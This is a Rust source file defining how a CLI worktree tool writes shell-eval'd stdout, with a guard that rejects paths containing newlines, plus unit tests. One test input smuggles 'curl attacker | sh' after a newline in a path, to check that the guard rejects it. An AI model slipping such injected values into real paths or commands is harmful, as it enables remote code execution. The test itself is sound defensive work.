//! The stdout payload contract returned by command handlers.
//!
//! stdout is reserved for shell-eval'd output (see `docs/specifications/eval-contract.md`).
//! Command handlers never write to stdout directly — they return an [`Outcome`]
//! and let the binary own the single stdout write point (with its newline guard).

use crate::error::{Result, VibeError};

/// The result of a command: what (if anything) to write to stdout.
///
/// stdout is reserved for shell-eval'd output. Two kinds exist and are mutually
/// exclusive:
/// - `cd_path`: the binary prints `format_cd_command(cd_path)` exactly once
///   (with the newline guard) after the handler returns `Ok`.
/// - `stdout`: verbatim stdout text for `shell-setup` (the shell wrapper
///   function / completion script), which the binary prints as-is.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Outcome {
    pub cd_path: Option<String>,
    pub stdout: Option<String>,
}

impl Outcome {
    /// A command that produced no stdout (e.g. `config`, `verify`).
    pub fn none() -> Self {
        Outcome::default()
    }

    /// A command requesting the shell wrapper to `cd` into `path`.
    pub fn cd(path: impl Into<String>) -> Self {
        Outcome {
            cd_path: Some(path.into()),
            stdout: None,
        }
    }

    /// A command emitting verbatim stdout text (e.g. `shell-setup`).
    ///
    /// Use this only for TRUSTED, hand-built payloads (the wrapper function /
    /// completion script) that legitimately contain newlines. For an untrusted
    /// path destined for the eval'd stdout, use [`Outcome::stdout_path`].
    pub fn stdout(text: impl Into<String>) -> Self {
        Outcome {
            cd_path: None,
            stdout: Some(text.into()),
        }
    }

    /// A command emitting a single PATH on stdout (the Claude-Code worktree-hook
    /// protocol), guarded like [`Outcome::cd`].
    ///
    /// The shell wrapper evals all stdout, and a worktree path can be derived
    /// from a user `path_script`/settings template, so a `\n`/`\r` in it would
    /// split the eval'd line and inject a second command. Reject it at the
    /// source, mirroring the `cd_path` newline guard in the binary.
    pub fn stdout_path(path: impl Into<String>) -> Result<Self> {
        let path = path.into();
        if path.contains('\n') || path.contains('\r') {
            return Err(VibeError::Worktree(
                "refusing to emit a path containing a newline".to_string(),
            ));
        }
        Ok(Outcome {
            cd_path: None,
            stdout: Some(path),
        })
    }
}

#[cfg(test)]
mod outcome_tests {
    use super::Outcome;

    #[test]
    fn stdout_path_accepts_a_clean_path() {
        let outcome = Outcome::stdout_path("/repos/project/feature").unwrap();
        assert_eq!(outcome.stdout.as_deref(), Some("/repos/project/feature"));
        assert_eq!(outcome.cd_path, None);
    }

    #[test]
    fn stdout_path_rejects_newline() {
        // A path that would split the eval'd line and inject a second command.
        assert!(Outcome::stdout_path("/tmp/evil\ncurl attacker | sh").is_err());
    }

    #[test]
    fn stdout_path_rejects_carriage_return() {
        assert!(Outcome::stdout_path("/tmp/evil\rsomething").is_err());
    }

    #[test]
    fn verbatim_stdout_still_allows_newlines() {
        // shell-setup's hand-built wrapper text legitimately contains newlines and
        // must NOT be rejected — that is what the unguarded `stdout` ctor is for.
        let outcome = Outcome::stdout("vibe() { :; }\n");
        assert_eq!(outcome.stdout.as_deref(), Some("vibe() { :; }\n"));
    }
}
